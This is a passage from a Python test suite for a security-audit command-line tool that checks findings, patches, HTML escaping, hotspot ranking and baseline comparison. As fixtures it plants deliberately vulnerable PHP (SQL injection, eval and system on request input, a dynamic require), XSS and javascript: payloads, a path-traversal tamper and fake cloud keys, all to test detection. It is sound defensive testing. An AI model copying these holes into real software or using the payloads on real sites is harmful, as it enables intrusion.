        report = self.proj / "security-audit-report"
        self.assertEqual(self.load_findings()["findings"][0]["patch"], "patches/F-001.patch")
        md = (report / "findings" / "F-001.md").read_text(encoding="utf-8")
        self.assertIn("## Patch", md)
        self.assertIn("```diff", md)
        self.run_cli("validate", ".")
        rows = json.loads(self.run_cli("patch", ".", "--json").stdout)
        self.assertEqual([(r["id"], r["ok"], r["touches_location"]) for r in rows], [("F-001", True, True)])

        # editing the code above the hunk is an offset, still clean
        src = self.proj / "app" / "Http" / "Controllers" / "UserController.php"
        write(src, "<?php\n// audited\n" + src.read_text(encoding="utf-8")[len("<?php\n"):])
        self.run_cli("validate", ".")

        # once the cited code changes, the patch is stale: validate and `patch` fail
        write(src, src.read_text(encoding="utf-8").replace("users WHERE", "accounts WHERE"))
        val = json.loads(self.run_cli("validate", ".", "--json", expect=None).stdout)
        self.assertTrue(any("patch patches/F-001.patch" in e and "does not match" in e for e in val["errors"]),
                        val["errors"])
        self.run_cli("patch", ".", expect=1)
        self.run_cli("render", ".", expect=None)
        self.assertIn("does not apply", (report / "findings" / "F-001.md").read_text(encoding="utf-8"))

        # attach later with `patch`, orphan patch files are warned about
        write(src, src.read_text(encoding="utf-8").replace("accounts WHERE", "users WHERE"))
        self.add_key_finding()
        self.run_cli("patch", ".", "--finding", "F-002", "--file", str(good))
        self.assertEqual(self.load_findings()["findings"][1]["patch"], "patches/F-002.patch")
        val = json.loads(self.run_cli("validate", ".", "--json", expect=None).stdout)
        self.assertTrue(any("F-002: patch" in w and "does not touch" in w for w in val["warnings"]), val["warnings"])
        write(report / "patches" / "F-099.patch", good.read_text(encoding="utf-8"))
        val = json.loads(self.run_cli("validate", ".", "--json", expect=None).stdout)
        self.assertTrue(any("F-099.patch has no matching finding" in w for w in val["warnings"]))
        self.run_cli("patch", ".", "--finding", "F-001", expect=2)   # needs --file too
        (report / "patches" / "F-099.patch").unlink()
        self.run_cli("finish", ".", expect=None)
        summ = json.loads((report / "summary.json").read_text(encoding="utf-8"))
        self.assertEqual(summ["patches"]["attached"], 2)
        self.assertEqual(summ["patches"]["apply_cleanly"], 2)

    def test_html_report_is_self_contained_and_escapes_repo_text(self):
        self.init()
        fix = self.root / "fix.diff"
        write(fix, "--- a/app/Http/Controllers/UserController.php\n+++ b/app/Http/Controllers/UserController.php\n"
                   "@@ -4,3 +4,3 @@\n         $id = $_GET['id'];\n"
                   "-        $db->query(\"SELECT * FROM users WHERE id = $id\");\n"
                   "+        $db->prepare(\"SELECT * FROM users WHERE id = ?\")->execute([$id]);\n     }\n")
        self.run_cli(*self._finding_args("--patch", str(fix), "--title", "SQLi <script>alert(1)</script> lookup",
                                         "--reference", "https://cwe.mitre.org/data/definitions/89.html",
                                         "--reference", "javascript:alert(1)"))
        report = self.proj / "security-audit-report"
        self.run_cli("render", ".")
        self.assertFalse((report / "REPORT.html").exists())  # opt-in
        self.assertIn("REPORT.html", self.run_cli("render", ".", "--html").stdout)
        page = (report / "REPORT.html").read_text(encoding="utf-8")
        self.assertTrue(page.startswith("<!DOCTYPE html>"))
        self.assertIn("Content-Security-Policy", page)
        self.assertIn("default-src 'none'", page)
        self.assertNotIn("<script", page.lower())
        self.assertIn("SQLi &lt;script&gt;alert(1)&lt;/script&gt; lookup", page)
        self.assertNotRegex(page, r"(?i)<(?:link|img|iframe|object|embed)\b|\bsrc=|@import|url\(")
        self.assertIn('href="https://cwe.mitre.org/data/definitions/89.html"', page)
        self.assertNotIn('href="javascript:', page)
        self.assertIn('id="F-001"', page)
        self.assertIn('href="#F-001"', page)  # P1 -> listed under top risks
        self.assertIn('class="d-add"', page)
        self.assertIn('class="d-del"', page)
        self.assertIn("applies cleanly", page)
        self.assertIn('<ol class="trace">', page)
        self.assertIn("Coverage ledger", page)
        self.assertIn("app/Http/Controllers/UserController.php", page)
        self.assertIn("prefers-color-scheme:dark", page)
        # a tampered patch path outside the report dir must never be inlined into REPORT.html
        write(self.proj / "outside-secret.txt", "TOP_SECRET_OUTSIDE_REPORT_SENTINEL\n")
        fj = report / "findings.json"
        fdata = json.loads(fj.read_text(encoding="utf-8"))
        fdata["findings"][0]["patch"] = "../outside-secret.txt"
        fj.write_text(json.dumps(fdata, indent=2), encoding="utf-8")
        self.run_cli("render", ".", "--html")
        tampered = (report / "REPORT.html").read_text(encoding="utf-8")
        self.assertNotIn("TOP_SECRET_OUTSIDE_REPORT_SENTINEL", tampered)
        self.assertIn("patch path must be inside the report dir", tampered)
        fdata["findings"][0]["patch"] = "patches/F-001.patch"
        fj.write_text(json.dumps(fdata, indent=2), encoding="utf-8")
        (report / "REPORT.html").unlink()
        self.run_cli("finish", ".", "--html", expect=None)
        self.assertTrue((report / "REPORT.html").is_file())

    def test_audit_py_is_a_thin_entry_point_over_audit_lib(self):
        # audit.py only loads tooling/audit_lib (by file location) and re-exports it.
        self.assertLess(len(AUDIT.read_text(encoding="utf-8").splitlines()), 150)
        sys.path.insert(0, str(HERE))
        try:
            import audit
        finally:
            sys.path.pop(0)
        lib = sys.modules["audit_lib"]
        self.assertEqual(Path(lib.__file__).resolve().parent, HERE / "audit_lib")
        self.assertIs(audit.validate_schema, lib.namespace["validate_schema"])
        self.assertEqual(audit.PACK_DIR, HERE.parent)
        # every part sees every other part's names, and `audit.X = fake` reaches all of them
        deps = sys.modules["audit_lib.deps"]
        orig = audit.http_json
        try:
            fake = lambda *a, **k: None  # noqa: E731
            audit.http_json = fake
            self.assertIs(deps.http_json, fake)
            self.assertIs(sys.modules["audit_lib.cli"].http_json, fake)
        finally:
            audit.http_json = orig
        self.assertIs(deps.http_json, orig)
        # a look-alike audit_lib / part in the working directory is never imported, and the pack stays unwritten
        planted = self.proj / "audit_lib"
        planted.mkdir()
        for name in ("__init__.py", "core.py", "cli.py"):
            (planted / name).write_text("raise SystemExit('planted module ran')\n", encoding="utf-8")
        (self.proj / "core.py").write_text("raise SystemExit('planted module ran')\n", encoding="utf-8")
        cache = HERE / "audit_lib" / "__pycache__"
        had_cache = cache.exists()
        p = self.run_cli("--version")
        self.assertIn("audit.py", p.stdout)
        p = self.run_cli("modules", ".")
        self.assertNotIn("planted", p.stdout + p.stderr)
        if not had_cache:
            self.assertFalse(cache.exists(), "audit.py wrote bytecode into the pack")
        # hint commands still name audit.py, not a part file
        self.init()
        p = self.run_cli("status", ".")
        self.assertNotIn("audit_lib", p.stdout)

    def test_doctor_reports_health_without_writing(self):
        p = self.run_cli("doctor", ".", "--json")
        rep = json.loads(p.stdout)
        checks = {c["id"]: c for c in rep["checks"]}
        self.assertTrue(rep["ok"], rep)
        self.assertEqual(set(checks), {"python", "encoding", "git", "pack", "scanners", "mcp", "target"})
        self.assertEqual(checks["pack"]["status"], "ok")
        self.assertIn("no audit yet", checks["target"]["detail"])
        self.assertFalse((self.proj / "security-audit-report").exists())
        self.assertIn("Ready", self.run_cli("doctor", ".").stdout)
        self.init()
        self.assertIn("audit in progress", self.run_cli("doctor", ".").stdout)
        # a damaged copy of the pack fails with a hint (exit 1)
        broken = self.root / "pack-copy" / "security-audit"
        shutil.copytree(HERE.parent, broken, ignore=shutil.ignore_patterns("__pycache__", "audit-test-*", "evals"))
        (broken / "modules.json").write_text("{not json", encoding="utf-8")
        (broken / "SKILL.md").unlink()
        p = subprocess.run([sys.executable, "-I", str(broken / "tooling" / "audit.py"), "doctor", str(self.proj),
                            "--json"], capture_output=True, text=True, encoding="utf-8", timeout=60)
        self.assertEqual(p.returncode, 1, p.stderr)
        pack = {c["id"]: c for c in json.loads(p.stdout)["checks"]}["pack"]
        self.assertEqual(pack["status"], "fail")
        self.assertIn("missing SKILL.md", pack["detail"])
        self.assertIn("invalid JSON modules.json", pack["detail"])
        self.assertEqual({c["id"]: c for c in json.loads(p.stdout)["checks"]}["mcp"]["status"], "info")

    def test_signal_hygiene_comment_sinks_zero_hotspots_and_patch_overlap(self):
        sys.path.insert(0, str(HERE))
        try:
            import audit
        finally:
            sys.path.pop(0)
        # 1. dangerous sinks on pure comment lines are skipped; code lines and secrets in comments are not
        write(self.proj / "resources" / "js" / "legacy.js",
              "// eval(userInput) was removed in 2024\n  // document.write(x)\nconst a = eval(input);\n"
              "// key: AKIAABCDEFGHIJKLMNOP\n")
        write(self.proj / "scripts" / "deploy.py", "#!/usr/bin/env python3\n# os.system(cmd) is gone\nimport os\n")
        write(self.proj / "database" / "seed.sql", "-- mysqli_query was here\nSELECT 1;\n")
        self.init()
        raw = self.proj / "security-audit-report" / "raw"
        self.run_cli("scan", ".", "--native-only")
        sinks = (raw / "grep-dangerous-sinks.txt").read_text(encoding="utf-8")
        self.assertIn("resources/js/legacy.js:3: [dangerous-sink:eval]", sinks)
        self.assertNotIn("legacy.js:1:", sinks)
        self.assertNotIn("legacy.js:2:", sinks)
        self.assertNotIn("deploy.py", sinks)
        self.assertIn("app/Http/Controllers/UserController.php:5: [dangerous-sink:db-query]", sinks)
        self.assertIn("legacy.js:4:", (raw / "grep-secret-patterns.txt").read_text(encoding="utf-8"))
        self.assertTrue(audit.is_comment_line("php", "  # eval($x)"))
        self.assertFalse(audit.is_comment_line("php", "#[Route('/x')]"))
        self.assertFalse(audit.is_comment_line("py", "x = 1  # eval(y)"))
        self.assertFalse(audit.is_comment_line("html", "// eval(x)"))
        # 2. a test file whose score rounds down to 0 is not a hotspot; the same text outside tests is
        weak = "<?php\n$token = md5($seed);\n"
        self.assertEqual(audit.score_hotspot_text("tests/Unit/MathTest.php", weak), {})
        self.assertGreater(audit.score_hotspot_text("app/Support/Math.php", weak)["score"], 0)
        # 3. two findings whose patches rewrite the same lines are flagged (each applies alone, not both)
        base = ("--- a/app/Http/Controllers/UserController.php\n+++ b/app/Http/Controllers/UserController.php\n"
                "@@ -4,3 +4,3 @@\n         $id = $_GET['id'];\n"
                "-        $db->query(\"SELECT * FROM users WHERE id = $id\");\n+%s\n     }\n")
        one, two = self.root / "one.diff", self.root / "two.diff"
        write(one, base % "        $db->prepare(\"SELECT * FROM users WHERE id = ?\")->execute([$id]);")
        write(two, base % "        $db->query(\"SELECT * FROM users WHERE id = \" . (int) $id);")
        self.add_finding("--patch", str(one))
        self.add_key_finding()
        p = self.run_cli("patch", ".", "--finding", "F-002", "--file", str(two))
        self.assertIn("warning: F-002 and F-001", p.stdout)
        val = json.loads(self.run_cli("validate", ".", "--json", expect=None).stdout)
        self.assertTrue(any("F-001 and F-002" in w and "overlap" in w for w in val["warnings"]), val["warnings"])
        rows = {r["id"]: r for r in json.loads(self.run_cli("patch", ".", "--json").stdout)}
        self.assertEqual((rows["F-001"]["conflicts_with"], rows["F-002"]["conflicts_with"]), (["F-002"], ["F-001"]))
        self.assertIn("overlapping pair", self.run_cli("patch", ".").stdout)
        # span arithmetic: disjoint, adjacent, insertion points and file creation
        self.assertFalse(audit._spans_overlap([1, 3], [4, 2]))
        self.assertTrue(audit._spans_overlap([1, 3], [3, 2]))
        self.assertTrue(audit._spans_overlap([5, 0], [3, 4]))
        self.assertFalse(audit._spans_overlap([9, 0], [3, 4]))
        self.assertTrue(audit._spans_overlap([0, 0], [0, 0]))
        self.assertFalse(audit._spans_overlap([0, 0], [1, 2]))

    def _finding_args(self, *extra):
        return ["new-finding", ".", "--title", "SQL injection in user lookup", "--priority", "P1",
                "--status", "Probable", "--cwe", "CWE-89", "--owasp", "A05",
                "--file", "app/Http/Controllers/UserController.php", "--line", "5",
                "--trace", "UserController.php:4 - $_GET[id] enters",
                "--refutation", "checked casts, middleware and prepared statements; none apply",
                "--impact", "an attacker can read or modify any user row",
                "--fix", "use a bound parameter"] + list(extra)

    def test_validation_plan_and_needs_validation_md(self):
        self.init()
        self.add_finding()
        w = json.loads(self.run_cli("validate", ".", "--json").stdout)["warnings"]
        self.assertTrue(any("F-001: Probable without a validation_plan" in x for x in w), w)
        self.run_cli("new-finding", ".", "--title", "Hard-coded AWS key", "--priority", "P0", "--status", "Possible",
                     "--cwe", "CWE-798", "--file", "config/keys.php", "--line", "2",
                     "--trace", "config/keys.php:2 - literal key", "--refutation", "not a test fixture",
                     "--impact", "cloud account access", "--fix", "rotate and load from env",
                     "--validation-plan", "ask the owner to check the key id in IAM (never call AWS with it)")
        self.run_cli("render", ".")
        report = self.proj / "security-audit-report"
        nv = (report / "NEEDS-VALIDATION.md").read_text(encoding="utf-8")
        self.assertLess(nv.index("F-002"), nv.index("F-001"))  # P0 before P1
        self.assertIn("check the key id in IAM", nv)
        self.assertIn("**missing**", nv)  # F-001 has no plan
        self.assertIn("## Validation plan", (report / "findings" / "F-002.md").read_text(encoding="utf-8"))
        w = json.loads(self.run_cli("validate", ".", "--json").stdout)["warnings"]
        self.assertFalse(any("F-002" in x and "validation_plan" in x for x in w), w)
        self.run_cli("finish", ".")
        summary = json.loads((report / "summary.json").read_text(encoding="utf-8"))
        self.assertEqual(summary["needs_validation"], 2)

    def test_spotcheck_samples_records_and_gates_final(self):
        self.init()
        self.add_finding()  # F-001, P1
        for i in range(4):  # F-002..F-005, P3
            self.run_cli("new-finding", ".", "--title", "Verbose error page %d" % i, "--priority", "P3",
                         "--status", "Confirmed", "--cwe", "CWE-209", "--file", "routes/web.php", "--line", "3",
                         "--trace", "routes/web.php:3 - handler", "--refutation", "debug on", "--poc", "curl",
                         "--impact", "info leak", "--fix", "APP_DEBUG=false")
        out = json.loads(self.run_cli("spotcheck", ".", "--json").stdout)
        self.assertEqual(out["sample"], ["F-001", "F-002", "F-003", "F-004"])  # P1 + next three
        report = self.proj / "security-audit-report"
        self.assertIn("root-cause", (report / "SPOT-CHECK.md").read_text(encoding="utf-8"))
        # final without the spot-check: strict blocks it
        data = self.load_findings()
        data["meta"]["status"] = "final"
        (report / "findings.json").write_text(json.dumps(data), encoding="utf-8")
        w = json.loads(self.run_cli("validate", ".", "--json").stdout)["warnings"]
        self.assertTrue(any("spot-check is incomplete" in x and "F-001" in x for x in w), w)
        self.run_cli("spotcheck", ".", "--record", "F-003", "--result", "fail", expect=2)  # fail needs a note
        self.run_cli("spotcheck", ".", "--record", "F-001", "--record", "F-002", "--record", "F-003",
                     "--record", "F-004", "--result", "pass", "--reviewer", "verifier", "--note", "ok")
        w = json.loads(self.run_cli("validate", ".", "--json").stdout)["warnings"]
        self.assertFalse(any("spot-check" in x or "spot_check" in x for x in w), w)
        self.run_cli("spotcheck", ".", "--record", "F-003", "--result", "fail", "--note", "fix misses import()")
        w = json.loads(self.run_cli("validate", ".", "--json").stdout)["warnings"]
        self.assertTrue(any("F-003 failed the spot-check" in x for x in w), w)
        self.run_cli("spotcheck", ".", "--record", "F-003", "--result", "pass", "--note", "fixed")
        # editing a checked finding makes its result stale
        data = self.load_findings()
        data["findings"][0]["fix"] = "use a bound parameter and validate id"
        (report / "findings.json").write_text(json.dumps(data), encoding="utf-8")
        w = json.loads(self.run_cli("validate", ".", "--json").stdout)["warnings"]
        self.assertTrue(any("F-001 changed after its spot-check" in x for x in w), w)
        self.run_cli("render", ".")
        self.assertIn("Appendix D — Pre-final spot-check",
                      (report / "REPORT.md").read_text(encoding="utf-8"))

    def test_status_json_has_next_steps(self):
        self.run_cli("status", ".", "--json", expect=0)  # not initialised is still a valid answer
        self.init()
        p = self.run_cli("status", ".", "--json")
        data = json.loads(p.stdout)
        self.assertTrue(data["initialised"])
        self.assertIn("next", data)
        self.assertEqual(data["findings"], 0)

    def test_init_writes_intake_questions_and_status_tracks_answers(self):
        report = self.proj / "security-audit-report"
        self.init()
        qpath = report / "questions.md"
        text = qpath.read_text(encoding="utf-8")
        qs = re.findall(r"(?m)^## Q(\d+)\. (.+)$", text)
        self.assertTrue(5 <= len(qs) <= 8, qs)
        self.assertIn("Laravel", text)                        # worded for the detected stack
        self.assertIn("`app/`", text)                         # scope question lists real components
        self.assertEqual(text.count("**Answer:**"), len(qs))
        st = json.loads(self.run_cli("status", ".", "--json").stdout)
        self.assertEqual((st["intake"]["questions"], st["intake"]["answered"]), (len(qs), 0))
        self.assertTrue(any("intake questions" in s for s in st["next"]))

        # owner answers two; a TODO is not an answer
        parts = text.split("_(unanswered)_")
        text = parts[0] + "Session cookie login; roles user and admin; only admins create admins." + parts[1] + \
            "Unknown - single tenant as far as the owner knows." + parts[2] + "TODO" + "_(unanswered)_".join(parts[3:])
        write(qpath, text)
        st = json.loads(self.run_cli("status", ".", "--json").stdout)
        self.assertEqual(st["intake"]["answered"], 2)
        self.assertEqual(st["intake"]["open"][0], "Q3")
        self.init()                                           # re-init keeps the answers
        self.assertIn("only admins create admins", qpath.read_text(encoding="utf-8"))

        # the report lists the answers as audit basis; a final report with open questions is a warning
        self.run_cli("render", ".")
        md = (report / "REPORT.md").read_text(encoding="utf-8")
        self.assertIn("**Owner intake** (`questions.md`): 2 of %d answered; still open: Q3" % len(qs), md)
        self.assertIn("only admins create admins", md)
        data = self.load_findings()
        data["meta"]["status"] = "final"
        write(report / "findings.json", json.dumps(data))
        val = json.loads(self.run_cli("validate", ".", "--json", expect=None).stdout)
        self.assertTrue(any("owner intake questions Q3" in w for w in val["warnings"]))
        summary_like = json.loads(self.run_cli("status", ".", "--json").stdout)["intake"]
        self.assertEqual(summary_like["answered"], 2)

        # --force regenerates but backs up recorded answers first
        self.run_cli("init", ".", "--mode", "standard", "--force")
        self.assertTrue(list(report.glob("questions.md.bak-*")))
        self.assertIn(INTAKE_PLACEHOLDER, qpath.read_text(encoding="utf-8"))

    def test_triage_mode_has_no_intake_questionnaire(self):
        self.run_cli("init", ".", "--mode", "triage")
        self.assertFalse((self.proj / "security-audit-report" / "questions.md").exists())
        st = json.loads(self.run_cli("status", ".", "--json").stdout)
        self.assertIsNone(st["intake"])

    def test_detect_write_creates_inventory(self):
        self.run_cli("detect", ".", "--write")
        report = self.proj / "security-audit-report"
        self.assertTrue((report / "inventory.json").exists())
        self.assertTrue((report / "inventory.md").exists())
        inv = json.loads((report / "inventory.json").read_text(encoding="utf-8"))
        self.assertTrue(any(x["id"] == "php" for x in inv["languages"]))
        self.assertTrue(any(x["id"] == "laravel" for x in inv["frameworks"]))
        self.assertTrue(inv["entrypoints"]["routes"])

    def test_detect_ranks_hotspots_deterministically(self):
        write(self.proj / "app" / "Http" / "Controllers" / "UploadController.php", """<?php
class UploadController {
    public function store() {
        if (!isset($_SESSION['user'])) { return; }
        move_uploaded_file($_FILES['f']['tmp_name'], '/var/www/up/' . $_POST['name']);
        eval($_POST['code']);
        system($_GET['cmd']);
    }
}
""")
        write(self.proj / "tests" / "UploadTest.php", (self.proj / "app" / "Http" / "Controllers" /
                                                         "UploadController.php").read_text(encoding="utf-8"))
        write(self.proj / "app" / "Support" / "Str.php", "<?php\nfunction slug($s) { return strtolower($s); }\n")
        a = json.loads(self.run_cli("detect", ".", "--json").stdout)
        b = json.loads(self.run_cli("detect", ".", "--json").stdout)
        self.assertEqual(a["hotspots"], b["hotspots"])  # same tree, same ranking
        paths = [h["path"] for h in a["hotspots"]]
        self.assertEqual(paths[0], "app/Http/Controllers/UploadController.php")
        top = a["hotspots"][0]
        self.assertEqual(top["risk"], "critical")
        self.assertIn("eval", top["sinks"])
        self.assertGreater(top["signals"]["upload"], 0)
        self.assertEqual(top["score"], sum(top["breakdown"].values()))
        # identical code under tests/ ranks lower; files without any signal are not listed
        test_row = next(h for h in a["hotspots"] if h["path"] == "tests/UploadTest.php")
        self.assertTrue(test_row["test_path"])
        self.assertLess(test_row["score"], top["score"])
        self.assertNotIn("app/Support/Str.php", paths)
        self.assertIn("app/Http/Controllers/UserController.php", paths)
        self.assertEqual(a["hotspot_stats"]["scored"], len(a["hotspots"]))
        self.assertEqual(next(c for c in a["components"] if c["path"] == "app")["hotspot"], top["score"])
        # modules stays fast: no per-file scoring
        self.run_cli("modules", ".")
        self.run_cli("detect", ".", "--write")
        md = (self.proj / "security-audit-report" / "inventory.md").read_text(encoding="utf-8")
        self.assertIn("## Hotspots (read these first)", md)
        self.assertIn("| 1 | `app/Http/Controllers/UploadController.php` |", md)

    def test_hotspots_order_coverage_and_status_until_reviewed(self):
        write(self.proj / "app" / "Http" / "Controllers" / "AdminController.php",
              "<?php\nclass AdminController {\n  function run() {\n    eval($_POST['x']);\n"
              "    shell_exec($_GET['c']);\n    $db->query(\"DELETE FROM users WHERE id=\" . $_GET['id']);\n  }\n}\n")
        write(self.proj / "app" / "Helpers" / "env.php", "<?php\nfunction lang() { return $_GET['lang'] ?? 'en'; }\n")
        self.init()
        inv = json.loads((self.proj / "security-audit-report" / "inventory.json").read_text(encoding="utf-8"))
        self.assertIn("app/Helpers/env.php", [h["path"] for h in inv["hotspots"]])
        cov = json.loads((self.proj / "security-audit-report" / "coverage.json").read_text(encoding="utf-8"))
        first = cov["components"][0]
        self.assertEqual((first["path"], first["kind"]), ("app/Http/Controllers/AdminController.php", "hotspot"))
        self.assertGreater(first["hotspot"], 0)
        self.assertIn("hotspot score", first["notes"])
        self.run_cli("validate", ".")  # the extra coverage field passes the schema
        status = json.loads(self.run_cli("status", ".", "--json").stdout)
        todo = [h["path"] for h in status["hotspots"]["top_unreviewed"]]
        self.assertEqual(todo[0], "app/Http/Controllers/AdminController.php")
        self.assertTrue(any("hotspot" in s for s in status["next"]))
        self.run_cli("coverage", ".", "--set", "app/Http/Controllers/AdminController.php", "--status", "full")
        status = json.loads(self.run_cli("status", ".", "--json").stdout)
        self.assertNotIn("app/Http/Controllers/AdminController.php",
                         [h["path"] for h in status["hotspots"]["top_unreviewed"]])
        self.assertEqual(status["hotspots"]["unreviewed"], status["hotspots"]["total"] - 1)
        # a reviewed parent component covers the files under it unless a more specific row says otherwise
        self.run_cli("coverage", ".", "--set", "app/", "--status", "skimmed")
        status = json.loads(self.run_cli("status", ".", "--json").stdout)
        todo = {h["path"]: h for h in status["hotspots"]["top_unreviewed"]}
        self.assertNotIn("app/Helpers/env.php", todo)   # low score, no row of its own -> covered by app/
        self.assertEqual(todo["app/Http/Controllers/UserController.php"]["ledger_row"],
                         "app/Http/Controllers/UserController.php")  # its own not-reviewed row wins
        # re-running init keeps the auditor's status on the hotspot row
        self.init()
        cov = json.loads((self.proj / "security-audit-report" / "coverage.json").read_text(encoding="utf-8"))
        row = next(c for c in cov["components"] if c["path"] == "app/Http/Controllers/AdminController.php")
        self.assertEqual(row["status"], "full")

    def add_key_finding(self):
        return self.run_cli("new-finding", ".", "--title", "Hard-coded cloud access key", "--priority", "P1",
                            "--status", "Confirmed", "--cwe", "CWE-798", "--owasp", "A04",
                            "--file", "config/keys.php", "--line", "2",
                            "--trace", "keys.php:2 - literal key assigned",
                            "--trace", "keys.php:2 - shipped in the repository",
                            "--refutation", "checked for env lookups and vault indirection; none",
                            "--impact", "anyone with the repo can use the cloud account",
                            "--fix", "rotate the key and load it from the environment")

    def snapshot_report(self, name):
        dest = self.root / name
        shutil.copytree(self.proj / "security-audit-report", dest)
        shutil.rmtree(self.proj / "security-audit-report")
        return dest

    def test_compare_classifies_against_baseline_and_carries_over_refutations(self):
        # --- audit 1: two findings, two refutations
        self.init()
        self.add_finding()                      # F-001 SQLi in UserController.php:5
        self.add_key_finding()                  # F-002 key in config/keys.php:2
        self.run_cli("reject", ".", "--candidate", "route parameter reaches a query", "--file", "routes/web.php",
                     "--line", "3", "--rule", "dangerous-sink:db-query", "--reason", "only an int-cast id reaches it")
        self.run_cli("reject", ".", "--candidate", "dynamic require of autoload", "--file", "public/index.php",
                     "--line", "2", "--rule", "dangerous-sink:dynamic-include", "--reason", "constant path, no input")
        prev = self.snapshot_report("audit-1")

        # --- code changes between audits: key removed, index.php edited, controller untouched
        write(self.proj / "config" / "keys.php", "<?php\n$key = getenv('CLOUD_KEY');\n")
        write(self.proj / "public" / "index.php", "<?php\nrequire $_GET['boot'];\n")

        # --- audit 2
        self.init()
        self.run_cli("compare", ".", expect=2)  # nothing recorded yet
        self.run_cli("compare", ".", "--baseline", str(self.proj / "security-audit-report"), expect=2)  # itself
        self.run_cli("new-finding", ".", "--title", "Request id trusted without authorisation", "--priority", "P2",
                     "--status", "Probable", "--cwe", "CWE-639", "--owasp", "A01",
                     "--file", "app/Http/Controllers/UserController.php", "--line", "4",
                     "--trace", "UserController.php:4 - $_GET[id] read", "--trace", "no ownership check follows",
                     "--refutation", "looked for policies and middleware; none", "--impact", "read other users",
                     "--fix", "authorise the lookup")                                          # NEW
        res = json.loads(self.run_cli("compare", ".", "--baseline", str(prev), "--carry-over", "--json").stdout)
        by_class = {c: [r.get("id") or r.get("baseline_id") for r in res["items"] if r["class"] == c]
                    for c in res["counts"]}
        self.assertEqual(by_class["NEW"], ["F-001"])
        self.assertEqual(by_class["MISSING"], ["F-001"])    # baseline F-001: code still there, not re-reported
        self.assertEqual(by_class["FIXED"], ["F-002"])      # baseline F-002: cited line is gone
        self.assertEqual(res["carried_over"], 1)
        self.assertEqual([r["baseline_id"] for r in res["reopened"]], ["R-002"])
        data = self.load_findings()
        carried = [r for r in data["rejected"] if r.get("carried_from")]
        self.assertEqual((carried[0]["file"], carried[0]["line"]), ("routes/web.php", 3))
        self.assertTrue(carried[0]["carried_from"].startswith("R-001"))
        # running carry-over again does not duplicate the import
        self.run_cli("compare", ".", "--baseline", str(prev), "--carry-over")
        self.assertEqual(len([r for r in self.load_findings()["rejected"] if r.get("carried_from")]), 1)

        # MISSING and re-opened items are evidence-gate warnings: a final report needs a decision on each
        val = json.loads(self.run_cli("validate", ".", "--json", expect=None).stdout)
        self.assertTrue(any("baseline F-001" in w for w in val["warnings"]))
        self.assertTrue(any("R-002" in w and "re-opened" in w for w in val["warnings"]))
        self.run_cli("validate", ".", "--strict", expect=1)
        status = json.loads(self.run_cli("status", ".", "--json").stdout)
        self.assertEqual(status["comparison"]["counts"]["MISSING"], 1)
        self.assertTrue(any("baseline items" in s for s in status["next"]))

        # settle them: re-report the SQLi (PERSISTENT) and re-refute index.php after re-checking it
        self.add_finding()
        self.run_cli("reject", ".", "--candidate", "dynamic require of boot file", "--file", "public/index.php",
                     "--line", "2", "--reason", "re-checked: still reachable, recorded separately for the test")
        res = json.loads(self.run_cli("compare", ".", "--json").stdout)
        self.assertEqual(res["counts"]["PERSISTENT"], 1)
        self.assertEqual(res["counts"]["MISSING"], 0)
        self.assertEqual(res["reopened"], [])
        val = json.loads(self.run_cli("validate", ".", "--json", expect=None).stdout)
        self.assertFalse([w for w in val["warnings"] if "baseline" in w])

        # REPORT.md and summary.json carry the comparison; SARIF keeps the same fingerprint as compare
        self.run_cli("render", ".")
        report = (self.proj / "security-audit-report" / "REPORT.md").read_text(encoding="utf-8")
        self.assertIn("### Changes since the previous audit", report)
        self.assertRegex(report, r"\| FIXED \| - \| F-002 \| P1 \| Hard-coded cloud access key \|")
        summary = json.loads((self.proj / "security-audit-report" / "summary.json").read_text(encoding="utf-8"))
        self.assertEqual(summary["comparison"]["ids"]["FIXED"], ["F-002"])
        sarif = json.loads((self.proj / "security-audit-report" / "findings.sarif").read_text(encoding="utf-8"))
        fps = {r["properties"]["findingId"]: r["partialFingerprints"]["securityaiaudit/v1"]
               for r in sarif["runs"][0]["results"]}
        persistent = next(r for r in res["items"] if r["class"] == "PERSISTENT")
        self.assertEqual(fps[persistent["id"]], persistent["fingerprint"])

        # --- audit 3: the key comes back after audit 2 no longer reported it -> REGRESSED
        prev2 = self.snapshot_report("audit-2")
        write(self.proj / "config" / "keys.php", "<?php\n$key = 'AKIAQRSTUVWXYZABCDEF';\n")
        self.init()
        self.add_key_finding()
        res = json.loads(self.run_cli("compare", ".", "--baseline", str(prev2), "--json").stdout)
        regressed = [r for r in res["items"] if r["class"] == "REGRESSED"]
        self.assertEqual([r["baseline_id"] for r in regressed], ["F-002"])
        self.assertEqual(regressed[0]["matched_by"], "title")   # the snippet changed; CWE + file + title match

    def test_pack_and_agent_dirs_are_never_audited(self):
        # An installed pack contains deliberately vulnerable eval files; .claude contains the skill itself.
        write(self.proj / "security-audit" / "00-methodology.md", "# installed pack\n")
        write(self.proj / "security-audit" / "evals" / "seeded" / "evil.php",
              "<?php $db->query(\"SELECT * FROM t WHERE id = \" . $_GET['id']);\n")
        write(self.proj / ".claude" / "skills" / "security-audit" / "SKILL.md",
              "LLM prompt injection notes that must not be treated as project code\n")
        self.init()
        self.run_cli("scan", ".", "--native-only", "--offline")
        raw = self.proj / "security-audit-report" / "raw"
        for name in ["grep-dangerous-sinks.txt", "grep-secret-patterns.txt"]:
            self.assertNotIn("evil.php", (raw / name).read_text(encoding="utf-8"))
        inv = json.loads((self.proj / "security-audit-report" / "inventory.json").read_text(encoding="utf-8"))
        self.assertFalse(any("security-audit/evals" in m["path"] for m in inv["modules"]))
        self.assertFalse(any(x["id"] == "llm" for x in inv["rules"]))

    def test_diff_scopes_to_changed_files(self):
        if not shutil.which("git"):
            self.skipTest("git not installed")
        for cmd in (["git", "init", "-q"], ["git", "config", "user.email", "audit@example.invalid"],
                    ["git", "config", "user.name", "Audit Test"], ["git", "add", "."], ["git", "commit", "-qm", "base"]):
            subprocess.run(cmd, cwd=str(self.proj), check=True, capture_output=True)
        self.init()
        with open(self.proj / "app" / "Http" / "Controllers" / "UserController.php", "a", encoding="utf-8") as fh:
            fh.write("\n// changed\n")
        p = self.run_cli("diff", ".", "--base", "HEAD", "--json")
        data = json.loads(p.stdout)
        self.assertIn("app/Http/Controllers/UserController.php", data["files"])
        self.assertTrue((self.proj / "security-audit-report" / "diff-scope.md").exists())

    def test_schema_example_is_valid(self):
        schema = json.loads((HERE.parent / "templates" / "findings.schema.json").read_text(encoding="utf-8"))
        example = json.loads((HERE.parent / "templates" / "findings.example.json").read_text(encoding="utf-8"))
        sys.path.insert(0, str(HERE))
        try:
            import audit
            self.assertEqual(audit.validate_schema(example, schema), [])
        finally:
            sys.path.pop(0)

    def test_tools_catalog_lists_cross_platform_auto_tools(self):
